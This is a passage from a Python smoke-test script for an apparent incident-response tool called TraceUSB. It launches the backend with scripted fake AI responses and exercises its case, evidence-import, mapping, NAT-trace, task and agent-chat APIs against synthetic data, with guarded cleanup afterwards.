        if completed.returncode == 0 and output_path.is_file() and output_path.stat().st_size > 0:
            return output_path, "generated"
        last_error = completed.stderr.strip() or completed.stdout.strip()
    if output_path.exists():
        output_path.unlink()
    return None, last_error or "evtx_fixture_generation_failed"


def read_runtime_settings_snapshot(settings_file: Path) -> bytes | None:
    if not settings_file.is_file():
        return None
    return settings_file.read_bytes()


def restore_runtime_settings_snapshot(settings_file: Path, snapshot: bytes | None) -> None:
    if snapshot is None:
        if settings_file.exists():
            settings_file.unlink()
        return

    settings_file.parent.mkdir(parents=True, exist_ok=True)
    settings_file.write_bytes(snapshot)


def remove_smoke_case(home: Path, case_id: str, *, owned_by_this_run: bool) -> None:
    if not owned_by_this_run:
        return
    case_dir = (home / "cases" / case_id).resolve()
    cases_root = (home / "cases").resolve()
    if not case_dir.exists():
        return
    if not is_relative_to(case_dir, cases_root) or case_dir == cases_root:
        raise RuntimeError(f"Refusing to remove case outside cases root: {case_dir}")
    # Runtime artifacts can push a portable case path beyond the legacy
    # Win32 MAX_PATH boundary. Keep the allowlist check above on the normal
    # resolved path, then use the extended-length spelling for deletion.
    delete_target: Path | str = (
        Path("\\\\?\\" + str(case_dir)) if os.name == "nt" else case_dir
    )
    for attempt in range(10):
        try:
            shutil.rmtree(delete_target)
            return
        except FileNotFoundError:
            # Background Runtime/restore cleanup can remove one child between
            # rmtree's directory walk and unlink. Treat a fully disappeared
            # case as already cleaned; otherwise retry the bounded walk.
            if not case_dir.exists():
                return
            if attempt == 9:
                raise
            time.sleep(0.5)
        except PermissionError:
            if attempt == 9:
                raise
            time.sleep(0.5)


def remove_smoke_case_archive_export(
    home: Path,
    case_id: str,
    archive_result: dict[str, Any],
    *,
    owned_by_this_run: bool,
) -> None:
    if not owned_by_this_run:
        return
    archive_rel = str(archive_result.get("archive_dir_rel_path") or "")
    if not archive_rel:
        return
    archive_dir = (home / archive_rel).resolve()
    archive_case_root = (home / "exports" / "case-archives" / case_id).resolve()
    if not archive_dir.exists():
        return
    if not is_relative_to(archive_dir, archive_case_root) or archive_dir == archive_case_root:
        raise RuntimeError(f"Refusing to remove archive outside smoke archive root: {archive_dir}")
    shutil.rmtree(archive_dir)
    try:
        archive_case_root.rmdir()
    except OSError:
        pass


def remove_smoke_investigation_handoff_export(
    home: Path,
    case_id: str,
    handoff_result: dict[str, Any],
    *,
    owned_by_this_run: bool,
) -> None:
    if not owned_by_this_run:
        return
    handoff_rel = str(handoff_result.get("handoff_dir_rel_path") or "")
    if not handoff_rel:
        return
    handoff_dir = (home / handoff_rel).resolve()
    handoff_case_root = (
        home / "exports" / "investigation-handoffs" / case_id
    ).resolve()
    if not handoff_dir.exists():
        return
    if (
        not is_relative_to(handoff_dir, handoff_case_root)
        or handoff_dir == handoff_case_root
    ):
        raise RuntimeError(
            "Refusing to remove Handoff outside smoke Handoff root: "
            f"{handoff_dir}"
        )
    shutil.rmtree(handoff_dir)
    try:
        handoff_case_root.rmdir()
    except OSError:
        pass


def remove_smoke_restore_tmp(home: Path, *, owned_by_this_run: bool) -> None:
    if not owned_by_this_run:
        return
    restore_roots = [
        (
            (home / "_rt").resolve(),
            home.resolve(),
            "restore tmp outside TraceUSB home",
        ),
        (
            (home / "exports" / "case-archives" / "_restore_tmp").resolve(),
            (home / "exports" / "case-archives").resolve(),
            "restore tmp outside archive root",
        ),
    ]
    for restore_tmp, expected, message in restore_roots:
        if not restore_tmp.exists():
            continue
        if not is_relative_to(restore_tmp, expected) or restore_tmp == expected:
            raise RuntimeError(f"Refusing to remove {message}: {restore_tmp}")
        shutil.rmtree(restore_tmp)


def main() -> int:
    args = parse_args()
    home = Path(args.home).resolve()
    if not home.is_dir():
        raise FileNotFoundError(f"TraceUSB home not found: {home}")

    agent_runtime_info = {
        "agent_runtime_sidecar_present": False,
        "agent_runtime_component_manifest_valid": False,
        "agent_runtime_source_commit_matches": False,
        "agent_runtime_license_bundle_present": False,
    }
    agent_root = home / "runtime" / "agent"
    if args.require_agent_runtime or agent_root.is_dir():
        agent_runtime_info = verify_agent_runtime_before_smoke(home)
        if args.require_agent_runtime and agent_runtime_info.get("status") != "pass":
            for key in (
                "agent_runtime_sidecar_present",
                "agent_runtime_component_manifest_valid",
                "agent_runtime_source_commit_matches",
                "agent_runtime_license_bundle_present",
            ):
                print(f"{key}={agent_runtime_info.get(key, False)}")
            return 1

    runtime_settings_file = home / "config" / "runtime_settings.json"
    runtime_settings_snapshot = read_runtime_settings_snapshot(runtime_settings_file)
    prepare_smoke_case_target(home, args.case_id)
    smoke_case_owned = True
    assert_port_available(HOST, int(PORT))
    expected_recommendations_evidence_ref = f"EV-{args.case_id.split('-')[1]}-0001"

    runtime_python = Path(args.python).resolve() if args.python else detect_runtime_python(home)
    runtime_info = classify_runtime(home, runtime_python)
    gate_exit = enforce_runtime_gate(
        runtime_info,
        require_embedded=args.require_embedded_runtime,
    )
    if gate_exit != 0:
        return gate_exit

    manifest_info = {
        "manifest_verified": True,
        "manifest_file_count": 0,
        "manifest_missing_count": 0,
        "manifest_mismatch_count": 0,
        "manifest_unexpected_count": 0,
        "manifest_error": "",
    }
    if not args.skip_manifest_verify:
        manifest_info = verify_package_manifest_before_smoke(home)
        if not manifest_info["manifest_verified"]:
            for key, value in manifest_info.items():
                print(f"{key}={value}")
            return 1
    tshark_source_only_support_files_present = all(
        home.joinpath(relative_path).is_file()
        for relative_path in (
            "packaging/toolpacks/wireshark-tshark-4.6.7.lock.json",
            "scripts/prepare_tshark_toolpack.ps1",
            "scripts/probe_tshark_toolpack_closure.py",
            "scripts/probe_pcap_protocol_runtime_portable.py",
        )
    )
    tshark_pack_root = home / "tools" / "wireshark-tshark-4.6.7"
    tshark_source_only_pack_binary_absent = (
        not tshark_pack_root.exists()
        or not any(
            path.is_file() and path.suffix.casefold() in {".exe", ".dll"}
            for path in tshark_pack_root.rglob("*")
        )
    )
    registry_source_only_support_files_present = all(
        home.joinpath(relative_path).is_file()
        for relative_path in (
            "packaging/toolpacks/python-registry-e649a288.lock.json",
            "scripts/prepare_registry_toolpack.ps1",
            "scripts/probe_registry_hive_runtime_portable.py",
        )
    )
    registry_pack_root = home / "tools" / "python-registry-e649a288"
    registry_source_only_pack_absent = not registry_pack_root.exists()
    yara_x_source_only_support_files_present = all(
        home.joinpath(relative_path).is_file()
        for relative_path in (
            "packaging/toolpacks/yara-x-v1.19.0.lock.json",
            "scripts/prepare_yara_x_toolpack.ps1",
            "scripts/build_yara_ruleset_pack.py",
            "scripts/probe_yara_x_runtime_portable.py",
        )
    )
    yara_x_pack_root = home / "tools" / "yara-x-v1.19.0"
    yara_x_source_only_pack_absent = not yara_x_pack_root.exists()

    if runtime_python is not None:
        os.environ["TRACEUSB_PYTHON"] = str(runtime_python)
    fake_minimax_responses = json.dumps(
        [
            {
                "high_confidence_judgments": ["Portable smoke recommends continuing host triage."],
                "hypotheses": ["WIN-FIN-023 requires deeper persistence review."],
                "missing_info": ["Need startup items and scheduled tasks."],
                "recommended_tasks": ["Run Windows Quick Triage."],
                "recommended_commands": ["tasklist /svc"],
                "evidence_refs": [expected_recommendations_evidence_ref],
            },
            {
                "action": "run_command",
                "command_text": "echo TraceUSB agent loop smoke",
                "shell_type": "cmd",
                "reason": "portable smoke deterministic command",
            },
            {
                "action": "stop",
                "summary": "Portable smoke Agent Loop completed.",
                "next_steps": ["Review smoke Evidence ID."],
            },
        ],
        ensure_ascii=False,
    )
    test_codex_provider_script = json.dumps(
        {
            "schema_version": "traceusb.test_codex_provider_script.v1",
            "required_request_text": "这是授权的 portable smoke",
            "steps": [
                {
                    "kind": "tool",
                    "tool_name": "case_evidence_bundle_generate",
                    "call_id": "call-portable-smoke-bundle",
                    "arguments": {},
                },
                {
                    "kind": "text",
                    "text": (
                        "Portable Runtime synthetic bundle smoke completed. "
                        "No new Evidence authority or confirmed fact was created."
                    ),
                },
            ],
        },
        ensure_ascii=False,
    )

    sys.dont_write_bytecode = True
    sys.path.insert(0, str(home))
    from launcher import traceusb_launcher as launcher

    launcher.webbrowser.open = lambda url: True
    process = None
    case_archive_probe: dict[str, Any] = {}
    investigation_handoff_probe: dict[str, Any] = {}
    investigation_handoff_archive_cleanup: dict[str, Any] = {}
    dossier_status = 0
    dossier_body = b"{}"
    dossier: dict[str, Any] = {}
    try:
        process = launcher.launch_backend(
            traceusb_home=home,
            readiness_timeout_seconds=20,
            open_url=f"{BASE_URL}/",
            test_only_environment={
                "TRACEUSB_FAKE_MINIMAX_RESPONSES": fake_minimax_responses,
                "TRACEUSB_TEST_CODEX_PROVIDER_SCRIPT": (
                    test_codex_provider_script
                ),
            },
        )

        health_status, _, _ = request("GET", f"{BASE_URL}/api/health")
        root_status, root_type, root_body = request("GET", f"{BASE_URL}/")
        settings_status, _, settings_body = request("GET", f"{BASE_URL}/api/settings")
        readiness_status, _, readiness_body = request(
            "GET", f"{BASE_URL}/api/system/readiness"
        )
        scenario_status, _, scenario_body = request(
            "POST",
            f"{BASE_URL}/api/imports/scenarios/{args.scenario_id}/load",
            {
                "case_id": args.case_id,
                "case_name": "Portable Smoke Scenario",
                "customer_name": "Synthetic Lab",
            },
        )
        scenario_detail_status, _, scenario_detail_body = request(
            "GET",
            f"{BASE_URL}/api/imports/scenarios/multi-hop-trace-002",
        )
        scenario_verify_status, _, scenario_verify_body = request(
            "POST",
            f"{BASE_URL}/api/imports/scenarios/multi-hop-trace-002/verify",
            {"keep_case": False},
        )
        trace003_scenario_detail_status, _, trace003_scenario_detail_body = request(
            "GET",
            f"{BASE_URL}/api/imports/scenarios/multi-hop-trace-003",
        )
        trace003_verify_status, _, trace003_verify_body = request(
            "POST",
            f"{BASE_URL}/api/imports/scenarios/multi-hop-trace-003/verify",
            {"keep_case": False},
        )
        human_field_detail_status, _, human_field_detail_body = request(
            "GET",
            f"{BASE_URL}/api/imports/scenarios/human-ai-field-ir-001",
        )
        human_field_verify_status, _, human_field_verify_body = request(
            "POST",
            f"{BASE_URL}/api/imports/scenarios/human-ai-field-ir-001/verify",
            {"keep_case": False},
        )
        active_case_status, _, active_case_body = request(
            "PUT",
            f"{BASE_URL}/api/settings/active-case",
            {"case_id": args.case_id},
        )
        active_case_readback_status, _, active_case_readback_body = request(
            "GET",
            f"{BASE_URL}/api/settings",
        )
        case_create_conflict_status, _, case_create_conflict_body = (
            request_allow_http_error(
            "POST",
            f"{BASE_URL}/api/cases",
            {
                "case_id": args.case_id,
                "name": "Must Not Overwrite Portable Smoke Scenario",
                "customer_name": "Synthetic Conflict Probe",
            },
            )
        )
        case_bootstrap_pending_status, _, case_bootstrap_pending_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{args.case_id}/bootstrap",
        )
        case_bootstrap_request = {
            "operator_label": "portable-smoke-operator",
            "authorization_basis": "Repository-owned synthetic portable smoke",
            "authorized_target_scope": "Synthetic Case only; no external target",
            "investigation_objective": (
                "Validate the portable First-Run Case bootstrap authority."
            ),
            "authorization_confirmed": True,
        }
        case_bootstrap_complete_status, _, case_bootstrap_complete_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/bootstrap",
            case_bootstrap_request,
        )
        case_bootstrap_replay_status, _, case_bootstrap_replay_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/bootstrap",
            case_bootstrap_request,
        )
        case_bootstrap_readback_status, _, case_bootstrap_readback_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{args.case_id}/bootstrap",
        )
        evidence_search_status, _, evidence_search_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{args.case_id}/evidence/search?q=203.0.113.23&source_type=firewall_log",
        )
        evidence_search_repeat_status, _, evidence_search_repeat_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{args.case_id}/evidence/search?q=203.0.113.23&source_type=firewall_log",
        )
        evidence_search_metadata_status, _, evidence_search_metadata_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{args.case_id}/evidence/search?q=firewall_log",
        )
        evidence_pack_pre_graph_status, _, evidence_pack_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        evidence_pack_pre_tasks_status, _, evidence_pack_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        evidence_pack_pre_audit_status, _, evidence_pack_pre_audit_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )
        evidence_pack_retrieve_status, _, evidence_pack_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/evidence-pack/retrieve",
            {"query": "203.0.113.23", "limit": 4, "snippet_chars": 500},
        )
        evidence_pack_repeat_status, _, evidence_pack_repeat_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/evidence-pack/retrieve",
            {"query": "203.0.113.23", "limit": 4, "snippet_chars": 500},
        )
        smoke_secret_value = "smoke-secret-value"
        smoke_secret_path = (
            home
            / "cases"
            / args.case_id
            / "derived"
            / "smoke-secret-token.json"
        )
        smoke_secret_path.parent.mkdir(parents=True, exist_ok=True)
        smoke_secret_path.write_text(
            json.dumps({"note": f"MiniMax_API_KEY={smoke_secret_value}"}),
            encoding="utf-8",
        )
        evidence_pack_secret_status, _, evidence_pack_secret_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/evidence-pack/retrieve",
            {"query": smoke_secret_value, "limit": 4, "snippet_chars": 500},
        )
        try:
            smoke_secret_path.unlink()
        except FileNotFoundError:
            pass
        evidence_pack_post_graph_status, _, evidence_pack_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        evidence_pack_post_tasks_status, _, evidence_pack_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        evidence_pack_post_audit_status, _, evidence_pack_post_audit_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )
        persistence_preview_status, _, persistence_preview_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/persistence-analysis",
            {"commit": False},
        )
        persistence_commit_status, _, persistence_commit_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/persistence-analysis",
            {"commit": True},
        )
        persistence_repeat_status, _, persistence_repeat_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/persistence-analysis",
            {"commit": True},
        )
        persistence_commit = json.loads(persistence_commit_body.decode("utf-8"))
        persistence_traceability_edge_id = next(
            (
                edge_id
                for edge_id in persistence_commit.get("created_edge_ids", [])
                if edge_id.startswith("EDGE-PERSIST-")
            ),
            "",
        )
        if persistence_traceability_edge_id:
            persistence_traceability_status, _, persistence_traceability_body = request(
                "GET",
                f"{BASE_URL}/api/cases/{args.case_id}/traceability/edges/{persistence_traceability_edge_id}",
            )
        else:
            persistence_traceability_status = 0
            persistence_traceability_body = b"{}"
        nat_trace_status, _, nat_trace_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/nat-trace",
            {
                "foreign_ioc": "203.0.113.23",
                "public_egress_ip": "203.0.113.10",
                "router_interface": "10.10.0.1",
                "time_window_minutes": 5,
                "commit": False,
            },
        )
        log_import_source = home / "samples" / "scenarios" / args.scenario_id / "02_boundary_firewall.csv"
        log_import_status, _, log_import_body = request(
            "POST",
            f"{BASE_URL}/api/imports/evidence",
            {
                "case_id": args.case_id,
                "source_path": str(log_import_source),
                "source_type": "generic_log",
            },
        )
        upload_import_status, _, upload_import_body = multipart_request(
            f"{BASE_URL}/api/imports/upload",
            fields={"case_id": args.case_id, "source_type": "generic_log"},
            files={
                "file": (
                    "browser-upload.log",
                    b"browser upload 203.0.113.23 upload.example.net",
                    "text/plain",
                )
            },
        )
        staged_attachment_status, _, staged_attachment_body = multipart_request(
            f"{BASE_URL}/api/agent/attachments",
            fields={"case_id": args.case_id},
            files={
                "file": (
                    "agent-staged-smoke.log",
                    b"agent staged attachment smoke marker",
                    "text/plain",
                )
            },
        )
        staged_attachment_list_status, _, staged_attachment_list_body = request(
            "GET",
            (
                f"{BASE_URL}/api/agent/attachments?"
                f"case_id={urllib.parse.quote(args.case_id)}&limit=50"
            ),
        )
        bundle_pre_graph_status, _, bundle_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        bundle_pre_tasks_status, _, bundle_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        bundle_import_status, _, bundle_import_body = multipart_request(
            f"{BASE_URL}/api/imports/upload-bundle",
            fields={"case_id": args.case_id, "source_type": "generic_log"},
            files={
                "file": (
                    "bundle-smoke.zip",
                    build_bundle_smoke_zip(),
                    "application/zip",
                )
            },
        )
        bundle_post_graph_status, _, bundle_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        bundle_post_tasks_status, _, bundle_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        mapping_import_source = (
            home
            / "samples"
            / "scenarios"
            / args.scenario_id
            / "15_boundary_firewall_vendor_alt.csv"
        )
        mapping_import_status, _, mapping_import_body = request(
            "POST",
            f"{BASE_URL}/api/imports/evidence",
            {
                "case_id": args.case_id,
                "source_path": str(mapping_import_source),
                "source_type": "generic_log",
            },
        )
        mapping_import = json.loads(mapping_import_body.decode("utf-8"))
        mapping_schema_status, _, mapping_schema_body = request(
            "GET",
            f"{BASE_URL}/api/imports/mapping/schema",
        )
        mapping_schema = json.loads(mapping_schema_body.decode("utf-8"))
        mapping_suggest_status, _, mapping_suggest_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/imports/mapping/suggest",
            {"evidence_id": mapping_import["evidence_id"], "preview_limit": 20},
        )
        mapping_suggest = json.loads(mapping_suggest_body.decode("utf-8"))
        mapping_suggest_requires_manual_apply = not (
            home / "cases" / args.case_id / "derived" / "normalized"
        ).exists()
        builtin_mapping_template_status, _, builtin_mapping_template_body = request(
            "GET",
            f"{BASE_URL}/api/imports/mapping/builtin-templates",
        )
        builtin_mapping_templates = json.loads(
            builtin_mapping_template_body.decode("utf-8")
        )
        firewall_builtin_template = next(
            (
                item
                for item in builtin_mapping_templates.get("templates", [])
                if item.get("template_id")
                == "BMAPT-firewall_log-boundary-cn-alt-v1"
            ),
            {},
        )
        mapping_request = {
            "evidence_id": mapping_import["evidence_id"],
            "target_source_type": firewall_builtin_template.get(
                "target_source_type",
                "",
            ),
            "column_map": firewall_builtin_template.get("column_map", {}),
            "constants": firewall_builtin_template.get("constants", {}),
            "time_format": firewall_builtin_template.get("time_format"),
            "preview_limit": 2,
        }
        mapping_preview_status, _, mapping_preview_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/imports/mapping/preview",
            mapping_request,
        )
        builtin_mapping_template_prefill_preview_status = mapping_preview_status
        builtin_mapping_template_prefill_requires_manual_apply = not (
            home / "cases" / args.case_id / "derived" / "normalized"
        ).exists()
        mapping_apply_status, _, mapping_apply_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/imports/mapping/apply",
            mapping_request,
        )
        mapping_template_request = {
            "name": "Smoke firewall CN template",
            "target_source_type": "firewall_log",
            "column_map": mapping_request["column_map"],
            "constants": mapping_request["constants"],
            "time_format": mapping_request["time_format"],
        }
        mapping_template_save_status, _, mapping_template_save_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/imports/mapping/templates",
            mapping_template_request,
        )
        mapping_template_save = json.loads(mapping_template_save_body.decode("utf-8"))
        mapping_template_list_status, _, mapping_template_list_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{args.case_id}/imports/mapping/templates",
        )
        mapping_template_list = json.loads(mapping_template_list_body.decode("utf-8"))
        mapping_template_get_status, _, mapping_template_get_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{args.case_id}/imports/mapping/templates/{mapping_template_save.get('template_id', 'missing')}",
        )
        mapping_template_get = json.loads(mapping_template_get_body.decode("utf-8"))
        mapping_wizard_source = (
            home / "cases" / args.case_id / "imports" / "smoke" / "mapping-wizard-transform.csv"
        )
        mapping_wizard_source.parent.mkdir(parents=True, exist_ok=True)
        mapping_wizard_source.write_text(
            "事件时间,源地址,源端口,目的,NAT前缀,NAT后缀,协议动作\n"
            "2026/07/01 10:00:00,SRC=10.10.8.5,49152,203.0.113.23:443,203.0.113,10,TCP/允许\n"
            "2026/07/01 10:01:00,SRC=10.10.8.6,49153,198.51.100.8:53,203.0.113,11,UDP/允许\n",
            encoding="utf-8",
        )
        mapping_wizard_import_status, _, mapping_wizard_import_body = request(
            "POST",
            f"{BASE_URL}/api/imports/evidence",
            {
                "case_id": args.case_id,
                "source_path": str(mapping_wizard_source),
                "source_type": "generic_log",
            },
        )
        mapping_wizard_import = json.loads(mapping_wizard_import_body.decode("utf-8"))
        mapping_wizard_pre_graph_status, _, mapping_wizard_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        mapping_wizard_pre_tasks_status, _, mapping_wizard_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        mapping_wizard_pre_commands_status, _, mapping_wizard_pre_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        mapping_wizard_request = {
            "evidence_id": mapping_wizard_import["evidence_id"],
            "target_source_type": "firewall_log",
            "column_map": {
                "event_time": "事件时间",
                "src_port": "源端口",
            },
            "constants": {"timezone": "+08:00"},
            "time_format": "%Y/%m/%d %H:%M:%S",
            "transforms": {
                "src_ip": {
                    "type": "regex_extract",
                    "source_column": "源地址",
                    "pattern": r"SRC=(\d+\.\d+\.\d+\.\d+)",
                    "group": 1,
                },
                "dst_ip": {
                    "type": "split_part",
                    "source_column": "目的",
                    "separator": ":",
                    "index": 0,
                },
                "dst_port": {
                    "type": "split_part",
                    "source_column": "目的",
                    "separator": ":",
                    "index": 1,
                },
                "protocol": {
                    "type": "value_map",
                    "source_column": "协议动作",
                    "mapping": {"TCP/允许": "TCP", "UDP/允许": "UDP"},
                    "default": "UNKNOWN",
                },
                "nat_src_ip": {
                    "type": "merge",
                    "source_columns": ["NAT前缀", "NAT后缀"],
                    "separator": ".",
                },
            },
            "preview_limit": 2,
        }
        mapping_wizard_transform_preview_status, _, mapping_wizard_transform_preview_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/imports/mapping/preview",
            mapping_wizard_request,
        )
        mapping_wizard_apply_status, _, mapping_wizard_apply_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/imports/mapping/apply",
            mapping_wizard_request,
        )
        mapping_wizard_post_graph_status, _, mapping_wizard_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        mapping_wizard_post_tasks_status, _, mapping_wizard_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        mapping_wizard_post_commands_status, _, mapping_wizard_post_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        nat_trace_after_import_status, _, nat_trace_after_import_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/nat-trace",
            {
                "foreign_ioc": "203.0.113.23",
                "public_egress_ip": "203.0.113.10",
                "router_interface": "10.10.0.1",
                "time_window_minutes": 5,
                "commit": False,
            },
        )
        nat_trace_mapped_status, _, nat_trace_mapped_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/nat-trace",
            {
                "foreign_ioc": "203.0.113.23",
                "public_egress_ip": "203.0.113.10",
                "router_interface": "10.10.0.1",
                "time_window_minutes": 5,
                "commit": False,
            },
        )
        event_log_source = (
            home
            / "samples"
            / "scenarios"
            / args.scenario_id
            / "14_windows_security_events.json"
        )
        event_import_status, _, event_import_body = request(
            "POST",
            f"{BASE_URL}/api/imports/evidence",
            {
                "case_id": args.case_id,
                "source_path": str(event_log_source),
                "source_type": "windows_event_log",
            },
        )
        event_import = json.loads(event_import_body.decode("utf-8"))
        event_parse_status, _, event_parse_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/events/parse",
            {
                "evidence_id": event_import["evidence_id"],
                "max_events": 500,
                "preview": False,
            },
        )
        evtx_fixture_path, evtx_fixture_status = prepare_native_evtx_smoke_fixture(
            home / "cases" / args.case_id
        )
        if evtx_fixture_path is not None:
            evtx_import_status, _, evtx_import_body = request(
                "POST",
                f"{BASE_URL}/api/imports/evidence",
                {
                    "case_id": args.case_id,
                    "source_path": str(evtx_fixture_path),
                    "source_type": "windows_event_log",
                },
            )
            evtx_import = json.loads(evtx_import_body.decode("utf-8"))
            evtx_parse_status, _, evtx_parse_body = request(
                "POST",
                f"{BASE_URL}/api/cases/{args.case_id}/events/parse-evtx",
                {
                    "evidence_id": evtx_import["evidence_id"],
                    "max_events": 10,
                    "preview": False,
                },
            )
        else:
            evtx_import_status = 0
            evtx_parse_status = 0
            evtx_import_body = b"{}"
            evtx_parse_body = b"{}"
        recommendations_status, _, recommendations_body = request(
            "POST",
            f"{BASE_URL}/api/ai/recommendations",
            {
                "case_id": args.case_id,
                "focus": "Portable smoke recommendations",
                "use_evidence_pack": True,
                "evidence_pack_query": "203.0.113.23",
            },
        )
        task_create_status, _, task_create_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/tasks",
            {
                "title": "Portable smoke manual blocker task",
                "status": "waiting_customer",
                "priority": 80,
                "blocker_reason": "Portable smoke waiting for customer NAT export details.",
                "source": "manual",
            },
        )
        created_task = json.loads(task_create_body.decode("utf-8"))["task"]
        task_transition_status, _, task_transition_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/tasks/{created_task['task_id']}/transition",
            {
                "to_status": "ready",
                "note": "Portable smoke resumed task.",
                "new_evidence_id": expected_recommendations_evidence_ref,
            },
        )
        progress_artifact_status, _, progress_artifact_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/reports/progress-note",
        )
        loop_status, _, loop_body = request(
            "POST",
            f"{BASE_URL}/api/ai/direct-command-loop",
            {
                "case_id": args.case_id,
                "objective": "Portable smoke Agent Loop",
                "max_steps": 2,
                "use_evidence_pack": True,
                "evidence_pack_query": "203.0.113.23",
            },
        )
        loop_context_probe = json.loads(loop_body.decode("utf-8"))
        loop_context_packet_probe = loop_context_probe.get("context_packet") or {}
        loop_context_id_probe = str(loop_context_packet_probe.get("context_id", ""))
        ai_context_pre_graph_status, _, ai_context_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        ai_context_pre_tasks_status, _, ai_context_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        ai_context_list_status, _, ai_context_list_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/ai/contexts"
        )
        if loop_context_id_probe:
            ai_context_read_status, _, ai_context_read_body = request(
                "GET",
                f"{BASE_URL}/api/cases/{args.case_id}/ai/contexts/{loop_context_id_probe}",
            )
        else:
            ai_context_read_status = 0
            ai_context_read_body = b"{}"
        ai_context_post_graph_status, _, ai_context_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        ai_context_post_tasks_status, _, ai_context_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        notebook_pre_graph_status, _, notebook_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        notebook_pre_tasks_status, _, notebook_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        notebook_pre_audit_status, _, notebook_pre_audit_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )
        mission_status, _, mission_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/mission"
        )
        findings_status, _, findings_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/findings"
        )
        response_guidance_status, _, response_guidance_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/response-guidance"
        )
        notebook_status, _, notebook_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/notebook"
        )
        notebook_post_graph_status, _, notebook_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        notebook_post_tasks_status, _, notebook_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        notebook_post_audit_status, _, notebook_post_audit_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )
        agent_chat_pre_commands_status, _, agent_chat_pre_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        agent_backend = os.environ.get("TRACEUSB_AGENT_BACKEND", "").strip()
        agent_chat_message = (
            "导入 multi-hop-trace-002 并初步分析"
            if agent_backend == "legacy_deterministic"
            else (
                "这是授权的 portable smoke。必须调用 case_evidence_bundle_generate "
                "恰好一次并传入空对象，随后直接结束。Raw Evidence只作为manifest metadata，"
                "不要声称创建了新Evidence authority或confirmed fact，不要执行命令，"
                "不要调用其他工具。"
            )
        )
        agent_chat_status, _, agent_chat_body = request(
            "POST",
            f"{BASE_URL}/api/agent/chat",
            {
                "case_id": args.case_id,
                "message": agent_chat_message,
            },
        )
        agent_chat, agent_chat_runtime = resolve_agent_chat_response(
            agent_chat_status,
            agent_chat_body,
            home=home,
            case_id=args.case_id,
        )
        agent_chat_body = json.dumps(agent_chat, ensure_ascii=False).encode("utf-8")
        agent_history_db_path = home / "cases" / args.case_id / "case.db"
        agent_history_db_mtime_before = agent_history_db_path.stat().st_mtime_ns
        agent_run_history_status, _, agent_run_history_body = request(
            "GET",
